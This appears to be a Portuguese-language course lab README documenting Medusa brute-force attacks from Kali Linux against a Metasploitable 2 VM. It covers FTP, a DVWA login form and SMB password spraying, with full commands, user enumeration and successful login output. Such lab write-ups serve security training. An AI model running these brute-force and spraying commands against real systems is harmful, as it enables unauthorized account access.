# dio-lab-medusa-brute-force
Simulação de ataques de força bruta com Medusa e Kali Linux em ambiente controlado (VMs).
Consegui montar o ambiente de estudos no VirtualBox com uma rede Host-Only 192.168.56.0/24, Kali Linux 192.168.56.102 e Metasploitable 2 192.168.56.101
![Teste de conexão entre Kali e Metasploitable](images/images/ping-ambiente.png)
Cenário 1 — Força bruta em FTP com Medusa
Ambiente: Kali Linux 192.168.56.102 atacando o Metasploitable2
192.168.56.101, em rede Host-Only 192.168.56.0/24, no VirtualBox.
Teste feito somente neste laboratório próprio.
Serviço alvo: FTP na porta 21 — vsFTPd 2.3.4.
Wordlist usada
Lista pequena de teste, criada no Kali:
echo -e "msfadmin\npassword\n123456\nadmin" > /tmp/senhas.txt
Comando executado
medusa -h 192.168.56.101 -u msfadmin -P /tmp/senhas.txt -M ftp -n 21 -t 4 -f -v 6
-h 192.168.56.101: alvo
-u msfadmin: usuário testado
-P /tmp/senhas.txt: lista de senhas
-M ftp: módulo do serviço
-n 21: porta do FTP
-t 4: 4 tentativas em paralelo
-f: para ao encontrar a primeira senha válida
-v 6: nível de detalhe da saída
Resultado
2026-12-05 05:23:07 ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
O Medusa encontrou a senha logo na primeira tentativa da lista
(1 de 4).
Validação do acesso
ftp 192.168.56.101
Connected to 192.168.56.101.
220 (vsFTPd 2.3.4)
Name (192.168.56.101:cassiano): msfadmin
331 Please specify the password.
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp>
![Resultado do Medusa no FTP](images/images/ftp-medusa-result.png)
Cenário 2 — Força bruta em formulário web (DVWA) com Medusa
Ambiente: Kali Linux 192.168.56.102 atacando o Metasploitable2 192.168.56.101, em rede Host-Only 192.168.56.0/24, no VirtualBox. Teste feito somente neste laboratório próprio.
Serviço alvo: DVWA, módulo Brute Force, em Low, na porta 80 — http://192.168.56.101/dvwa/vulnerabilities/brute/. Login do DVWA: admin / password. Segurança do DVWA: Low.
Wordlist usada
Lista pequena de teste, criada no Kali:
echo -e "123456\nadmin\npassword\nletmein" > /tmp/senhas-dvwa.txt
Comando executado
medusa -h 192.168.56.101 -u admin -P /tmp/senhas-dvwa.txt -M web-form -m FORM:"/dvwa/vulnerabilities/brute/" -m DENY-SIGNAL:"Username and/or password incorrect." -m FORM-DATA:"GET?username=&password=&Login=Login" -m CUSTOM-HEADER:"Cookie: PHPSESSID=<SEU-PHPSESSID>; security=low" -t 1 -f -v 6
-h 192.168.56.101: alvo
-u admin: usuário testado
-P /tmp/senhas-dvwa.txt: lista de senhas
-M web-form: módulo de formulário web
-m FORM:"/dvwa/vulnerabilities/brute/": página do Brute Force
-m DENY-SIGNAL:"Username and/or password incorrect.": texto de falha. Se esse texto NÃO aparecer na resposta, o Medusa marca como sucesso.
-m FORM-DATA:"GET?username=&password=&Login=Login": o formulário do DVWA em Low usa GET, com usuário primeiro e senha depois.
-m CUSTOM-HEADER:"Cookie: PHPSESSID=<SEU-PHPSESSID>; security=low": o cookie da sessão logada no DVWA. O PHPSESSID é copiado no Firefox em F12 > Storage > Cookies, e muda a cada login — por isso não está escrito aqui.
-t 1: 1 tentativa por vez, para não confundir a resposta do formulário.
-f: para ao encontrar a primeira senha válida.
-v 6: nível de detalhe da saída.
Erro encontrado e correção
A primeira tentativa,  falhou com WARNING: Invalid method: CUSTOMHEADER e ERROR: ... error code 302 na primeira senha (123456).
A causa foram dois detalhes de sintaxe do Medusa v2.3, confirmados com medusa -M web-form -q:
O parâmetro é CUSTOM-HEADER, com hífen — não CUSTOMHEADER.
O método do FORM-DATA tem que ser GET em maiúsculo — não get.
Sem o cookie sendo enviado, o DVWA redirecionava (302) para a página de login, e o Medusa não conseguia ler a resposta. Com a correção, o ataque passou pelas senhas normalmente.
Resultado
O Medusa testou 123456 (1 de 4) e admin (2 de 4), e encontrou a senha em password (3 de 4), parando com -f:
2026-12-07 17:24:53 ACCOUNT FOUND: [web-form] Host: 192.168.56.101 User: admin Password: password [SUCCESS]
Validação do acesso
Testei manualmente na página Brute Force do DVWA, com admin / password, e apareceu "Welcome to the password protected area admin".
![Resultado do Medusa no DVWA](images/images/dvwa-medusa-result.png)
O que isso prova
O formulário do DVWA em Low não tem bloqueio por tentativas, nem CAPTCHA, nem token anti-CSRF. Com uma wordlist pequena, o Medusa testa as senhas uma a uma até acertar, e a senha password é uma das mais comuns — por isso estava na lista.
Fix DVWA image reference in README
Cenário 3 — Password spraying em SMB com Medusa
Ambiente: Kali Linux 192.168.56.102 atacando o Metasploitable2
192.168.56.101, em rede Host-Only 192.168.56.0/24, no VirtualBox.
Teste feito somente neste laboratório próprio.
Serviço alvo: SMB nas portas 139 e 445 — Samba 3.0.20-Debian.
Enumeração de usuários
nmap -p 139,445 -sV 192.168.56.101
smbclient -L //192.168.56.101 -N
enum4linux -a 192.168.56.101
Usuários enumerados: msfadmin, user, service, postgres, root.
Shares encontrados: print$, tmp, opt, IPC$, ADMIN$.
Política de senhas: tamanho mínimo 0 e nenhum bloqueio por
tentativas falhadas.
Comando executado — password spraying
Uma senha testada em muitos usuários, em vez de muitas
senhas em um só usuário:
medusa -h 192.168.56.101 -U /tmp/usuarios.txt -p msfadmin -M smbnt -t 4 -v 6
-U /tmp/usuarios.txt: lista de usuários do enum4linux
-p msfadmin: uma só senha para todos
-M smbnt: módulo SMB, porta 445
-t 4: 4 tentativas em paralelo
Sem -f: no spraying, o objetivo é achar todas as contas
  com aquela senha, não só a primeira.
Resultado
[2026-12-07 18:09:42 ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]]
Validação do acesso
smbclient //192.168.56.101/tmp -U msfadmin%msfadmin
smb: \> ls
[. D 0 Mon Dec 7 18:10:19 2026
.. D 0 Sun May 20 16:36:12 2012
.ICE-unix DH 0 Mon Dec 7 17:08:52 2026
.X11-unix DH 0 Mon Dec 7 17:09:01 2026
4558_jsvc_up R 0 Mon Dec 7 17:09:24 2026
.X0-lock HR 11 Mon Dec 7 17:09:01 2026]
![Resultado do Medusa no SMB](images/images/dvwa-medusa-result.png)
O que isso prova
A enumeração anônima do SMB entregou a lista de usuários
antes de qualquer senha, e o spraying encontrou contas
com senhas fracas e iguais ao nome do usuário. Com a
política sem lockout, um atacante pode testar senhas
em várias contas sem travar nenhuma.
